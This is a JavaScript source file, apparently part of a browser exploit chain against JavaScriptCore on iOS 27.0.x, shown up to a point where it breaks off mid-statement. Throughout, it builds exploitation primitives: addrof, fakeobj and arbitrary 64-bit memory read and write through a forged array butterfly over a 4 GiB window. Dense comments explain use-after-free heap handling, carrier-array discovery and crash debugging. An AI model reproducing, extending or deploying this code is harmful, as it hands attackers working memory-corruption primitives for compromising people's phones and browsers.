/* prims-portable.js — the page-level primitive API for w18 chain pages.
 *
 * One clean window, one quiet gate;
 * plant the primitives and hold the line.
 * Proven on the Lemon vPhone (iOS 27.0.1 / 24A446) in a good-bucket boot, and
 * written to be adopted verbatim by the Air (iOS 27.0 / 24A437) and by any
 * other 27.0.x boot whose chain page reaches its /e7 gate.
 *
 * Lifecycle
 * ---------
 * 1. Parse time: the API names exist as throwing stubs on `window`, so the
 *    Inspector sees them immediately:
 *
 *        window.addrof   -> function () { throw new Error("w18 not ready: <status>") }
 *
 *    `w18ready`, `w18status` and `w18info` sit beside them.  Every assignment
 *    is guarded by a `typeof` check, so a real definition from another file is
 *    never shadowed.
 *
 * 2. At /e7 the chain page builds the 4 GiB window [XA, XA + 0x100000000):
 *
 *        await plant8(XA - 8, 0x2000000020000000)   // public=vector=0x20000000
 *        await plant8(Vcell + 8, XA)                 // ARR's m_butterfly := XA
 *        window.__w18install(env)
 *
 *    `env` is the chain's own state; no Air address is hard-coded:
 *
 *      V, Vcell   the page's writable ArrayWithDouble and its JSCell
 *      XA         the window base (the chain's own A + the carrier offset)
 *      BND        window span in bytes (default 0x100000000)
 *      Barr       V's real butterfly, for the order-0 self-test
 *      H, H2      two 1-element contiguous arrays that the primitive uses as
 *                 its fake-node carriers; their element 0 is set to the array
 *                 itself, so each carrier identifies itself by content
 *      Bprop      the fake node's property butterfly (the expando store)
 *      cellEl     the JSElement wrapper cell; [cellEl+8] is the *live* Bprop
 *      EVc        the live JSEvent JSCell (PointerEvent carrier, 408 bytes)
 *      evCell     a live JSCell *below* XA, the out-of-window target
 *      winRead/winWrite  indexed Reflect.get/set on V while its base is XA
 *      write64At  the chain's 8-byte writer (the pool-based plant8), used
 *                 only for the two window plants above
 *      rd         the chain's independent 24-byte fake-node reader
 *      log, beacon, ua, href, carrier
 *
 *    The install itself costs no pool entry: it finds the two carriers and
 *    the writer cell with window reads and keeps a second ArrayWithDouble
 *    (`P2`) fixed at V's m_butterfly field, so the field is P2's element 0
 *    and every retarget is written, verified and restored by an element-0
 *    access that never depends on the target address or on the window.
 *
 * 3. The API:
 *
 *      addrof(obj)        -> BigInt JSCell
 *      fakeobj(cell)      -> object
 *      read64(a)          -> BigInt   (bounded to the window)
 *      write64(a, q)       -> bool     (bounded to the window)
 *      read64Any(a)       -> BigInt   (retarget + one access + restore)
 *      write64Any(a, q)    -> bool     (retarget + one access + restore)
 *      retarget(a)        -> bool     (V's m_butterfly := a, no access)
 *      restorePtr()       -> bool     (V's m_butterfly := the home: XA while
 *                                      the window is armed, Barr when
 *                                      disarmWin() parked it -- nc90)
 *      read32 / write32 / readBytes / writeBytes / readStr / writeStr
 *      selfTest()         -> bool     (mechanics on always-mapped addresses)
 *      phaseC()           -> Promise  (out-of-window)
 *      restore()          -> {ok, ...} (V, carriers and P2 back to their own)
 *
 * Every stage, gate and primitive call is mirrored to console.log; errors go
 * to console.error, and when the env carries `beacon` they also go to
 * `plog` so a run leaves a record even when the console is not read.
 *
 * No page path, port, host or Air address appears in this file.
 */
(function () {
  "use strict";

  if (typeof window.__w18install === "function") return;

  var VERSION = "prims-portable 2.0";
  var S = {
    ready: false,
    status: "parsed",
    stage: "parse",
    err: null,
    quiet: false,          /* nc33: env.quiet, set at install entry */
    mark: null             /* nc33: env.mark(name), the wire marker */
  };
  /* nc33 (RESEARCH.md §2.1.13): allocation-quiet mode.
     ?iso=1/ISOND passes env.quiet, because the install module is called in the
     window where the page has already stopped allocating on purpose and the
     heavy reporting of this file (a JSON.stringify per stage with a HEX
     replacer over address objects, a console.log, a __log push and a
     plog JSON body per call) is exactly the kind of synchronous
     allocation/GC-trigger that can fault over the carrier state.
       S.quiet  reporting path: no line build, no console, no __log push, no
                JSON, no beacon; stage() only records S.stage and calls S.mark.
       S.mark   the page's tiny wire marker (one /cont/pl_<n> sendBeacon, no
                payload), so a death inside install still names its stage.
     Absent env.quiet (the default path) every function below runs the original
     statements in the original order. */
  var BND = 0x100000000n;
  var HDR = 0x2000000020000000n;
  var PTR_LO = 0x100000000n;
  var PTR_HI = 0x200000000n;
  var ADDR_HI = 0x1000000000000n;
  var MARK = 0x3ff123456789abcdn;
  var E0 = 0x3ff199999999999an;      /* f64 1.1, the page's ARR[0] */
  var OLDGATE = "if (!Array.isArray(H) || !Array.isArray(H2)) " +
                "return fail(\"env.carriers\");";

  var AB = new ArrayBuffer(8);
  var RIDX = ["0", "1", "2", "3"];
  var RAPPLY = Reflect.apply;
  var F64 = new Float64Array(AB);
  var U64 = new BigUint64Array(AB);
  var U8 = new Uint8Array(AB);
  var NAMES = ["addrof", "fakeobj", "read64", "write64", "read32", "write32",
               "readBytes", "writeBytes", "readStr", "writeStr",
               "retarget", "restorePtr", "read64Any", "write64Any",
               "armWin", "disarmWin", "winArmed",
               "restore", "selfTest", "phaseC"];

  function HEX(v) {
    if (v === null || v === undefined) return null;
    if (typeof v === "bigint") return "0x" + v.toString(16);
    if (typeof v === "number") return "0x" + BigInt(Math.floor(v)).toString(16);
    return String(v);
  }
  function bitsOf(v) { F64[0] = v; return U64[0]; }
  function f64(q) { U64[0] = BigInt(q); return F64[0]; }
  function isPtr(v) {
    return typeof v === "bigint" && v >= PTR_LO && v < PTR_HI && (v & 7n) === 0n;
  }
  function isAddr(v) {
    /* nc66h: accept arm64e MTE-tagged data pointers: the top byte is the
       allocation tag, bits 55..0 are the canonical address.  Untagged values
       (tag 0) are unchanged. */
    if (typeof v !== "bigint" || v < 0n) return false;
    if ((v >> 56n) > 0xffn) return false;
    var c = v & 0x00ffffffffffffffn;
    return c > 0x10000n && c < ADDR_HI && (c & 7n) === 0n;
  }
  function fmt(v) {
    if (typeof v === "bigint") return HEX(v);
    if (Array.isArray(v)) return "[" + v.map(fmt).join(",") + "]";
    if (typeof v === "string") return JSON.stringify(v.slice(0, 120));
    if (v && typeof v === "object") return Object.prototype.toString.call(v);
    return String(v);
  }
  function js(v) {
    if (v === null || v === undefined) return null;
    try { return String(v); } catch (e) { return "<throw>"; }
  }

  function clog(kind, m) {
    if (S.quiet) return;              /* nc33: nothing built, nothing emitted */
    var line = "[w18] " + m;
    try {
      if (kind === "err") console.error(line);
      else console.log(line);
    } catch (e) {}
    try {
      (window.__log = window.__log || []).push(line);
    } catch (e) {}
    try {
      if (typeof S.beacon === "function")
        S.beacon("plog", JSON.stringify({ i: (window.__log || []).length, m: line }));
    } catch (e) {}
  }
  function log(m) { if (S.quiet) return; clog("log", m); }
  function elog(m) { if (S.quiet) return; clog("err", m); }
  /* nc33: the only quiet-side report is the page's one-beacon marker. */
  function qmark(n) {
    var mk = S.mark;
    if (typeof mk !== "function") return;
    try { mk(n); } catch (e) {}
  }
  /* nc33: stage() under quiet: record the stage, emit its short marker, and
     build none of the line/JSON/HEX/console/plog work.  The install call sites
     use stg() below so the {..} argument is not even allocated. */
  function stage(name, o) {
    S.stage = name;
    if (S.quiet) { qmark(name); return; }
    log("STAGE " + name + (o === undefined ? "" : " " + JSON.stringify(o, function (k, v) {
      return typeof v === "bigint" ? HEX(v) : v;
    })));
  }
  /* nc33: call-site guard.  Returns true (and marks `mk`, a short ASCII token)
     when quiet, so the caller skips building the verbose object literal:
         if (!stg("1/env", "1env")) stage("1/env", { ... });
     On the default path it sets S.stage (which stage() sets again, same value)
     and returns false, so the original statement runs unchanged. */
  function stg(name, mk) {
    S.stage = name;
    if (!S.quiet) return false;
    qmark(mk === undefined ? name : mk);
    return true;
  }
  function fail(gate, detail) {
    S.ready = false;
    S.err = gate;
    S.status = "failed:" + gate;
    window.w18ready = false;
    window.w18status = S.status;
    if (S.quiet) { qmark("FAIL_" + gate); return false; }
    elog("FAIL " + gate + (detail === undefined ? "" : " " + JSON.stringify(detail, function (k, v) {
      return typeof v === "bigint" ? HEX(v) : v;
    })));
    return false;
  }
  function ok() {
    S.ready = true;
    S.err = null;
    S.status = "ready";
    window.w18ready = true;
    window.w18status = S.status;
    if (S.quiet) { qmark("ok"); return true; }
    log("READY " + VERSION);
    return true;
  }

  /* ---------- parse-time stubs: visible in the Inspector at once ---------- */
  function stub(name) {
    var f = function () {
      var msg = "w18 not ready: " + S.status;
      elog(name + " called before /e7: " + msg);
      throw new Error(msg);
    };
    f.__w18stub = true;
    return f;
  }
  var stubbed = [];
  for (var si = 0; si < NAMES.length; si++) {
    var sn = NAMES[si];
    if (typeof window[sn] === "undefined") {
      window[sn] = stub(sn);
      stubbed.push(sn);
    }
  }
  if (typeof window.w18ready === "undefined") window.w18ready = false;
  if (typeof window.w18status === "undefined") window.w18status = "parsed";
  window.w18info = {
    version: VERSION,
    stage: "parse",
    status: "parsed",
    stubs: stubbed.slice(),
    names: NAMES.slice()
  };
  log("PARSED " + VERSION + " stubs=" + stubbed.length + "/" + NAMES.length +
      " status=" + window.w18status);

  /* ---------- the installer ---------- */
  window.__w18install = function (env) {
    if (S.ready) {
      log("install called while ready; no-op");
      return true;
    }
    try {
      return install(env);
    } catch (e) {
      return fail("throw", { err: String(e && e.stack || e).slice(0, 240) });
    }
  };

  function install(env) {
    if (!env || typeof env !== "object") return fail("env", { got: typeof env });

    var V = env.V, Vcell = env.Vcell, XA = env.XA;
    var Barr = isAddr(env.Barr) ? env.Barr : null;   /* nc90: the disarm target */
    var B = (typeof env.BND === "bigint" && env.BND > 0x1000n) ? env.BND : BND;
    var winRead = env.winRead, winWrite = env.winWrite;
    var write64At = env.write64At, rd = env.rd;
    var Bprop = env.Bprop, H = env.H, H2 = env.H2, EVc = env.EVc;
    var cellEl = env.cellEl;
    var WOFF = null;            /* P2's index of V's m_butterfly field */

    S.beacon = (typeof env.beacon === "function") ? env.beacon : null;
    /* nc33: quiet + marker are the page's choice (?iso=1 -> quiet:ISOND,
       mark:cPl).  Absent both, this is a no-op pair of assignments and every
       report below is the original one. */
    S.quiet = !!env.quiet;
    S.mark = (typeof env.mark === "function") ? env.mark : null;
    /* nc35 (RESEARCH.md §2.1.14): the page pre-materialises the builtin
       static functions it uses post-free and passes them here (env.RGET/RSET/
       ISARR/MCEIL/FROMCC; nc40 adds KEYS = Object.keys).  With ?iso=1 every
       `Reflect.get`/`Reflect.set`/
       `Array.isArray`/`Math.ceil`/`String.fromCharCode`/`Object.keys` lookup in the
       install path is replaced by these direct references, so no lazy static
       slot can be reified over the freed chunk (nc33a/nc34ba died in
       JITThunks::hostFunctionStub).  Without them (default path, any non-ISO
       env) each falls back to the original expression, evaluated exactly where
       it always was. */
    var RGET = (typeof env.RGET === "function") ? env.RGET : Reflect.get;
    var RSET = (typeof env.RSET === "function") ? env.RSET : Reflect.set;
    var ISARR = (typeof env.ISARR === "function") ? env.ISARR : Array.isArray;
    var MCEIL = (typeof env.MCEIL === "function") ? env.MCEIL : Math.ceil;
    var FROMCC = (typeof env.FROMCC === "function") ? env.FROMCC : String.fromCharCode;
    /* nc40 (RESEARCH.md §2.1.19): Object.keys is a lazy static function
       slot too, and the PUB loop below (the last statement before `instd`) was
       the one unhoisted get-by-id left on the post-free install path -- nc39ba
       died in JITThunks::hostFunctionStub / reifyStaticProperty there.  The page
       passes its pre-free reference (ISO_FN.keys) as env.KEYS. */
    var KEYS = (typeof env.KEYS === "function") ? env.KEYS : Object.keys;

    if (!stg("1/env", "1env")) stage("1/env", {
      V: ISARR(V), Vcell: HEX(Vcell), XA: HEX(XA),
      BND: HEX(B), Bprop: HEX(Bprop), H: ISARR(H),
      H2: ISARR(H2), EVc: HEX(EVc), ev: HEX(env.evCell),
      cellEl: HEX(cellEl), Hbuf: HEX(env.Hbuf), H2buf: HEX(env.H2buf),
      Hcell: HEX(env.Hcell), H2cell: HEX(env.H2cell),
      Barr: HEX(env.Barr), rd: typeof rd, write64At: typeof write64At,
      carrier: env.carrier
    });

    /* ---- 1. gates ----
       The gate that killed the pl5 install was exactly
           if (!Array.isArray(H) || !Array.isArray(H2)) return fail("env.carriers");
       and it fired on objects the page had logged as H:true,H2:true a few
       microseconds earlier, because the chain's plant8 writes run between the
       page's check and this call and can make the carrier cell unreadable as
       an array.  Typing is therefore only LOGGED here, never enforced, and
       carriers are found by CONTENT (see 3). */
    if (!ISARR(V)) return fail("env.V");
    if (!isPtr(Vcell)) return fail("env.Vcell", { Vcell: HEX(Vcell) });
    if (!isAddr(XA) || (XA & 7n) !== 0n) return fail("env.XA", { XA: HEX(XA) });
    if (typeof winRead !== "function" || typeof winWrite !== "function")
      return fail("env.windoww");
    if (typeof write64At !== "function")
      log("W18 WARN no write64At (the chain planted the window before this call)");
    if (typeof rd !== "function") return fail("env.rd");

    var END = XA + B;

    window.w18info = {
      version: VERSION,
      stage: "install",
      status: "installing",
      base: HEX(XA),
      end: HEX(END),
      bnd: HEX(B),
      carrier: env.carrier || { name: "PointerEvent", size: 408, resolver: 416, mTarget: 0x38 },
      ua: env.ua || (typeof navigator !== "undefined" ? navigator.userAgent : null),
      href: env.href || (typeof location !== "undefined" ? location.href : null),
      stubs: stubbed.slice()
    };

    /* ---- 1a. window primitives (0 pool entries) ----
       `wr`/`ww` only reach [XA, END); XA-8 and anything below XA need the
       retarget form `rr`/`rw`, which sets V's butterfly through Vcell+8 and
       then does one access, so it covers the whole 4 GiB space and still
       costs no pool entry. */
    function inside(a) {
      return typeof a === "bigint" && a >= XA && a < END && (a & 7n) === 0n;
    }
    function wr(a) {
      if (!inside(a)) return null;
      /* nc90: the window get is only the window while V's butterfly is XA.
         Disarmed (butterfly on Barr) indexes 0/1 would serve Barr's own
         elements as window qwords -- a silent wrong read.  Refuse and let the
         rr caller fall through to the retarget loop.  Pre-P2 (fieldOf null)
         the state is unknowable and the bootstrap needs the fast path, so the
         gate only applies once P2 exists. */
      if (P2OK() && fieldOf() !== XA) return null;
      if (typeof winRead === "function") {
        /* nc37 (RESEARCH.md §2.1.16): the 1g/1h pair is a PER-READ marker.
           In the quiet install (S.quiet, ?iso=1) it was ~66 of the ~94 beacons a
           run emitted -- every scan slot, every retarget verification and every
           field read paid two sendBeacon/fetch strings in exactly the window where
           the freed-then-carrier R is being walked, and after ~100 beacons the
           ISOND transport fell back into the (invisible) GC queue.  A death in a
           read is still named by the enclosing stage marker (pl_3s<k>, pl_3cs,
           pl_3c, pl_4p2, ...), so the quiet path emits no per-read marker at all.
           Default path (S.quiet false) is byte for byte unchanged. */
        if (S.quiet) return winRead(a);
        if (!stg("1g/wr-win", "1g")) stage("1g/wr-win", { a: HEX(a) });
        var w = winRead(a);
        if (!stg("1h/wr-win-done", "1h")) stage("1h/wr-win-done", { a: HEX(a), v: HEX(w) });
        return w;
      }
      try {
        var v = RGET(V, String((a - XA) >> 3n));
        return (typeof v === "number") ? bitsOf(v) : null;
      } catch (e) { return null; }
    }
    function ww(a, q) {
      if (!inside(a)) return false;
      if (typeof winWrite === "function") return winWrite(a, q);
      /* nc90: license the fast put on the fresh header.  A put beyond the
         public length of the forged Double butterfly takes JSC's
         beyond-vector-length slow path, which scans publicLength elements
         descending from the window top -- a multi-GB walk that dies in a
         reserved region (nc85a/nc88a, putByIndex +15016).  With the fresh HDR
         (public=vector=0x20000000) every index the window can express is
         in-bounds and the store is direct; a damaged XA-8 header (the heap
         rewrites that word: 131073, pointer halves) must never fast-put, so
         those take the header-independent retarget write. */
      if (RGET(V, "length") !== 0x20000000)
        return (typeof write64Any === "function") ? write64Any(a, q) : false;
      try { RSET(V, String((a - XA) >> 3n), f64(q)); return true; }
      catch (e) { return false; }
    }
    function P2OK() { return typeof W !== "undefined" && W && WOFF !== null; }
    function fieldOf() {                    /* V's m_butterfly, read through P2 */
      if (!P2OK()) return null;
      try {
        var v = RGET(W, String(WOFF));
        return (typeof v === "number") ? bitsOf(v) : null;
      } catch (e) { elog("fieldOf " + String(e).slice(0, 80)); return null; }
    }
    function readField() {                  /* the field, before and after stage 4 */
      if (WOFF !== null) {
        var f = fieldOf();
        if (f !== null) return f;
      }
      return inside(Vcell + 8n) ? wr(Vcell + 8n) : null;
    }
    function winWriteRaw(a, q) {            /* the chain's window write, no anchor gate */
      if (!inside(a)) return false;
      /* nc90: same fresh-header license as ww, but fail closed -- the P2 path
         in writeField is the caller's real route, and a write64Any fallback
         here would recurse through tgt(). */
      if (RGET(V, "length") !== 0x20000000) return false;
      try {
        if (typeof winWrite === "function") return winWrite(a, q);
        RSET(V, String((a - XA) >> 3n), f64(q));
        return true;
      } catch (e) { return false; }
    }
    function writeField(q) {                /* the field := q, P2 first, then the window */
      if (P2OK() && setField(q) && fieldOf() === q) return true;
      if (!inside(Vcell + 8n)) return false;
      if (!winWriteRaw(Vcell + 8n, q)) return false;
      return wr(Vcell + 8n) === q;
    }
    function setField(q) {                  /* V's m_butterfly := q, through P2 */
      if (!P2OK()) return false;
      var d = f64(q);
      if (d !== d) { elog("setField(" + HEX(q) + "): NaN bits refused"); return false; }
      try { RSET(W, String(WOFF), d); return true; }
      catch (e) { elog("setField(" + HEX(q) + "): " + String(e).slice(0, 80)); return false; }
    }
    /* nc90: the retarget discipline's home.  The loops below stand V on a-8k
       for one access and then "restore" -- but the restore target is only XA
       while the window is armed.  After disarmWin() the home is Barr: an
       untgt() to XA there would silently re-arm the wide window across the
       very parks the park discipline is protecting.  armWin/disarmWin keep
       RHOME in step with the field. */
    var RHOME = XA;
    function tgt(a) {                       /* V's m_butterfly := a */
      if (!isAddr(a) || (a & 7n) !== 0n) return false;
      if (!inside(Vcell + 8n)) return false;
      if (WOFF === null && !inside(a)) return false;   /* no P2 yet: window only */
      var prev = readField();
      if (prev !== null && prev !== RHOME && !writeField(RHOME)) return false;
      if (!writeField(a)) return false;
      if (readField() === a) return true;   /* the field, through P2 */
      if (prev !== null) writeField(prev);  /* never leave V retargeted */
      return false;
    }
    function untgt() {                      /* V's m_butterfly := RHOME */
      return writeField(RHOME) && readField() === RHOME;
    }
    function rr(a) {                        /* absolute 8-byte read, 0 pops */
      if (!isAddr(a)) return null;
      if (inside(a)) {
        /* nc66: in-window fast path through the XA header.  nc66 bounded it
           to the first 512 MiB above XA and sent everything farther to the
           retarget loop below.  nc101 (NOTES nc101a): that bound destroyed
           the window for far-cluster geometries -- the ARR/carrier cluster
           sits 70-91 MiB above XA (nc93-95) and up to 1.69 GiB (nc101a:
           arrCell 0x17a8afa80 vs XA 0x111253bd0), so rr(Vcell+8) at install
           stage 2 took the retarget path, where tgt()'s readback
           verification is incoherent for a != XA (it reads element
           (Vcell+8-XA)>>3 through the NEW butterfly and lands at
           a+(Vcell+8-XA)), its failure restore is refused by the nc90 gate
           (length != 0x20000000 through the new bf), and V stays stranded
           at a with [a-8] served as the header -- the window dies and
           install fails window.v (nc93-95 "no-window"/"mismatch";
           nc101a "unproven" with pl/arr e=[arrCell+8, 0x4141..., ...] --
           the field's own address + burst residue through the dead
           butterfly).  wr() is safe for EVERY in-window target while the
           XA-8 header is fresh: the engine's single guard passes for every
           index < vectorLength 0x20000000 (= the whole 4 GiB window), and
           wr() carries its own P2-field gate; the page off() (LIM/FARI)
           gates the target address.  The retarget loop below remains the
           fallback for wr-null (damaged header) and out-of-window
           targets. */
        var wi = null;
        try { wi = wr(a); } catch (e) { wi = null; }
        if (wi !== null) return wi;
      }
      var v = null, x = null;
      /* nc66: a retarget read at element k with butterfly = a - 8k still
         reads the qword AT a (element k through bf=a-8k is [a]), and
         k=1 lets a JSCell field at cell+0x10 be read through the cell's
         own header.  String indexes come from the parse-time RIDX table,
         so no post-free String() allocation. */
      /* nc102b: pre-P2 the retarget loop is a strand hazard, not a
         fallback.  tgt()'s readback verification is incoherent for
         a != XA (it reads element (Vcell+8-XA)>>3 through the NEW
         butterfly -- lands at a+(Vcell+8-XA), garbage), and its failure
         restore writeField(prev) is refused by the nc90 gate (length
         reads through the STRANDED bf), so ONE refused verification
         kills the window: nc101a pl/arr e=[arrCell+8, 0x4141..., ...]
         (stranded at arrCell+8), nc102a failed:w.cell -> pl/arr len=0.
         Post-P2 the same loop is coherent -- writeField/readField are
         P2 element-0 accesses, base-independent -- so the loop stays for
         the post-install read64Any/retarget primitives.  Pre-P2 rr()
         fails closed to null: wr-null means off() refused the address or
         the header is damaged -- either way the read is not safely
         servable and the window must stay coherent on XA. */
      if (!P2OK()) return v;
      for (var k = 0; k < 4; k++) {
        var base = (k === 0) ? a : (a - 8n * BigInt(k));
        if (!isAddr(base)) break;
        if (!tgt(base)) continue;
        x = null;
        try { x = RGET(V, RIDX[k]); } catch (e) { x = null; }
        untgt();
        if (typeof x === "number") { v = bitsOf(x); break; }
        if (x !== null && typeof x === "object") {
          try { v = addrof(x); } catch (e) { v = null; }
          if (v !== null) break;
        }
      }
      return v;
    }

    /* ---- 2. the chain planted the window; prove it before trusting it ---- */
    var wslot = rr(Vcell + 8n);
    if (!stg("2/window-check", "2wc")) stage("2/window-check", { slot: HEX(wslot), want: HEX(XA),
      hdr: HEX((typeof env.HDR === "bigint") ? env.HDR : rr(XA - 8n)), wantHdr: HEX(HDR) });
    if (wslot !== XA) return fail("window.v", { slot: HEX(wslot) });
    var hslot = (typeof env.HDR === "bigint") ? env.HDR : rr(XA - 8n);
    if (!stg("2/hdr", "2hdr")) stage("2/hdr", { hslot: HEX(hslot), src: (typeof env.HDR === "bigint") ? "env" : "read" });
    if (hslot !== HDR) return fail("window.hdr", { hdr: HEX(hslot) });

    /* ---- 3. carriers: by content, never by typing ----
       The page publishes two fresh 1-element arrays on the fake node's
       expando stores (__D.__k1/__k2) AFTER every plant, with element 0 set
       to the array itself.  A carrier is therefore "a slot that holds a cell
       whose butterfly element 0 is that same cell" - pure address equality:
       no Array.isArray, no instanceof, no IndexingType constant, no EVc.
       The scan starts at Bprop-0x20 (slot 2) because slots 0/1 are the
       chain's __v/__e; it walks 12 slots and takes the first two carriers.

       Every typing predicate is evaluated once and logged, so a future boot
       can quote the exact values instead of guessing (that is how this gate
       was found: H:true on the page, false here). */
    /* nc33: under quiet this record cannot be reported (no plog, no JSON), so
       it is not built at all: no js()/String()/HEX() per field.  Every use
       below is null-guarded; the default path allocates the same object. */
    var carlog = S.quiet ? null : {
      gate: OLDGATE,
      H_isArr: ISARR(H), H2_isArr: ISARR(H2),
      H_inst: (H instanceof Array), H2_inst: (H2 instanceof Array),
      H_str: js(Object.prototype.toString.call(H)),
      H2_str: js(Object.prototype.toString.call(H2)),
      H_ctor: js(H && H.constructor && H.constructor.name),
      H2_ctor: js(H2 && H2.constructor && H2.constructor.name),
      H_len: (H && typeof H.length === "number") ? H.length : null,
      H2_len: (H2 && typeof H2.length === "number") ? H2.length : null,
      H_typeof: typeof H, H2_typeof: typeof H2,
      Bprop_env: HEX(Bprop), cellEl: HEX(cellEl)
    };
    var cars = [], scan = [], found = [];

    var Bp = isPtr(Bprop) ? Bprop : null;
    if (isAddr(cellEl)) {
      var live = rr(cellEl + 8n);          /* the expando store, after realloc */
      if (carlog) carlog.Bprop_live = HEX(live);
      if (isPtr(live)) Bp = live;
    }
    if (carlog) carlog.Bprop_used = HEX(Bp);

    if (Bp) {
      for (var k = 0; k < 12 && found.length < 2; k++) {
        var slot = Bp - 0x20n - BigInt(k) * 8n;
        /* Pre-beacon: if the cohort dies inside this scan, the last line names
           the slot being read instead of the last one that survived.  Costs one
           beacon per slot, the same order as the per-stage beacons the spray
           already emits.  A run whose log has this line is instrumented.
           nc33: under quiet the marker itself carries k (/cont/pl_3s<k>), so a
           death at slot k is visible with no payload, and the record keeps only
           the raw bigints the pairing branch below reads -- no HEX strings. */
        if (S.quiet) stg("3/scan", "3s" + k);
        else stage("3/scan", { k: k, slot: HEX(slot) });
        var cell = rr(slot);
        var rec = S.quiet ? { cell: cell, bf: null, self: false }
                          : { slot: HEX(slot), cell: HEX(cell) };
        if (isPtr(cell)) {
          var hd = rr(cell);
          var bf = rr(cell + 8n);
          if (S.quiet) rec.bf = bf;
          else { rec.hd = HEX(hd); rec.bf = HEX(bf); }
          if (!S.quiet && hd !== null) {
            rec.jt = Number((hd >> 40n) & 0xffn);
            rec.it = Number((hd >> 32n) & 0xffn);
          }
          if (isPtr(bf)) {
            var e0 = rr(bf);
            var sel = (e0 === cell);
            rec.self = sel;
            if (!S.quiet) rec.e0 = HEX(e0);
            if (sel) found.push({ cell: cell, bf: bf, slot: slot });
            else if (e0 !== null && e0 === EVc) cars.push({ cell: cell, bf: bf, slot: slot });
          }
        }
        scan.push(rec);
      }
    }
    if (!stg("3/carriers-scan", "3cs")) stage("3/carriers-scan", { self: found.length, evc: cars.length, scan: scan });
    if (carlog) { carlog.self = found.length; carlog.evc = cars.length; }

    /* wcell-hardening: map a carrier cell address back to the JS handle the
       page passed (H/H2, and H3/H4 when present).  No fallback: a scanned
       carrier with no JS handle cannot have its element 0 rewritten safely. */
    function handleFor(cell) {
      if (!isPtr(cell)) return null;
      if (isPtr(env.Hcell) && cell === env.Hcell) return H;
      if (isPtr(env.H2cell) && cell === env.H2cell) return H2;
      if (env.H3 && isPtr(env.H3cell) && cell === env.H3cell) return env.H3;
      if (env.H4 && isPtr(env.H4cell) && cell === env.H4cell) return env.H4;
      return null;
    }
    var CA = null, CB = null, src = null;
    if (found.length >= 2) {
      CA = { cell: found[0].cell, bf: found[0].bf, slot: found[0].slot };
      CB = { cell: found[1].cell, bf: found[1].bf, slot: found[1].slot };
      src = "content";
    } else if (cars.length >= 2) {
      CA = { cell: cars[0].cell, bf: cars[0].bf, slot: cars[0].slot };
      CB = { cell: cars[1].cell, bf: cars[1].bf, slot: cars[1].slot };
      src = "evc";       /* the old layout */
    } else if (isPtr(env.Hbuf) && isPtr(env.H2buf) && isPtr(env.H2cell)) {
      CA = { cell: isPtr(env.Hcell) ? env.Hcell : env.H2cell, bf: env.Hbuf, slot: null };
      CB = { cell: env.H2cell, bf: env.H2buf, slot: null };
      src = "env";
    } else if (found.length === 1) {
      /* one self-identifying carrier only: pair it with the other cell that
         sits next to it in the same expando store */
      for (var q = 0; q < scan.length && !CB; q++) {
        if (scan[q].self) continue;
        var c1 = scan[q].cell, b1 = scan[q].bf;
        if (!isPtr(c1) || !isPtr(b1)) continue;
        var e1 = rr(b1);
        if (e1 === null || !isPtr(e1)) { CB = { cell: c1, bf: b1, slot: null }; }
      }
      CA = { cell: found[0].cell, bf: found[0].bf, slot: found[0].slot };
      src = "content+pair";
    }
    if (carlog) carlog.src = src;
    if (!stg("3/carriers", "3c")) stage("3/carriers", carlog);
    if (!CA || !CB) return fail("carriers", carlog);
    if (CA.cell === CB.cell) return fail("carriers.same", carlog);
    if (!isAddr(CA.bf) || !isAddr(CB.bf)) return fail("carriers.bf", carlog);

    /* wcell-hardening: candidate pairs (primary + env alternates), each with
       its JS handle.  Preflight readability before any V/P2 write, and on a
       non-pointer rr(CA.bf) try the next pair instead of failing outright.
       All failures before P2 are fail-closed: only carrier element-0 slots
       were touched, V is still on XA. */
    CA.js = handleFor(CA.cell);
    CB.js = handleFor(CB.cell);
    var cand = [], candSeen = {};
    function addCand(a, b, s) {
      if (!a || !b || !a.js || !b.js || a.js === b.js) return;
      if (!isPtr(a.cell) || !isPtr(b.cell) || !isAddr(a.bf) || !isAddr(b.bf)) return;
      if (a.cell === b.cell) return;
      var k = HEX(a.cell) + ":" + HEX(a.bf) + ":" + HEX(b.cell) + ":" + HEX(b.bf);
      if (candSeen[k]) return;
      candSeen[k] = 1;
      cand.push({ CA: a, CB: b, src: s });
    }
    addCand(CA, CB, src);
    if (isPtr(env.Hcell) && isPtr(env.H2cell) && isPtr(env.Hbuf) && isPtr(env.H2buf))
      addCand({ cell: env.Hcell, bf: env.Hbuf, slot: null, js: H },
              { cell: env.H2cell, bf: env.H2buf, slot: null, js: H2 }, "env");
    if (env.H3 && env.H4 && isPtr(env.H3cell) && isPtr(env.H3buf) &&
        isPtr(env.H4cell) && isPtr(env.H4buf))
      addCand({ cell: env.H3cell, bf: env.H3buf, slot: null, js: env.H3 },
              { cell: env.H4cell, bf: env.H4buf, slot: null, js: env.H4 }, "env34");

    /* ---- 4. P2 = a second ArrayWithDouble, fixed at V's field forever ----
       Its m_butterfly is set to Vcell+8 once, so V's m_butterfly field is
       P2's element 0.  A retarget is an element-0 write, and the restore is
       an element-0 write too, so neither depends on the target address nor
       on the window, and the only IndexingHeader involved is V's own JSCell
       header at [Vcell]. */
    /* P2 is carried FROM THE PAGE (env.P2), not allocated here: the page
       creates it before /e7, so its JSCell is inside [XA, END); an
       install-time [1.25, 2.25] landed 759.4 MiB above XA (ip23f). */
    var W = env.P2;
    if (!ISARR(W)) return fail("w.p2car", { got: typeof W });
    var Wcell = null, Wbuf = null, D = null, okPair = null, pairTried = [];
    for (var pi = 0; pi < cand.length && !okPair; pi++) {
      var P = cand[pi], A = P.CA, Bc = P.CB;
      var preBf = rr(A.bf), preCell = rr(A.cell + 8n);
      if (preBf === null || preCell === null) {
        pairTried.push({ src: P.src, why: "unreadable", ca: HEX(A.cell),
          cabf: HEX(A.bf), preBf: HEX(preBf), preCell: HEX(preCell) });
        continue;
      }
      W[0] = 1.25;
      A.js[0] = W; Bc.js[0] = W;
      var wc = rr(A.bf);
      if (!isPtr(wc)) {
        pairTried.push({ src: P.src, why: "w.cell", wcell: HEX(wc),
          ca: HEX(A.cell), cabf: HEX(A.bf), cb: HEX(Bc.cell), cbbf: HEX(Bc.bf) });
        continue;
      }
      var wb = rr(A.cell + 8n);
      if (!isAddr(wb)) {
        pairTried.push({ src: P.src, why: "w.buf", wbuf: HEX(wb),
          ca: HEX(A.cell), cabf: HEX(A.bf) });
        continue;
      }
      CA = A; CB = Bc; src = P.src; Wcell = wc; Wbuf = wb; okPair = P;
    }
    if (!okPair) {
      /* wcell-hardening: carry the geometry in w18info so the page's
         /pl/install beacon includes it even when QEXT is a quiet no-op. */
      try { if (window.w18info) window.w18info.diag = {
        stage: "w.cell", src: src,
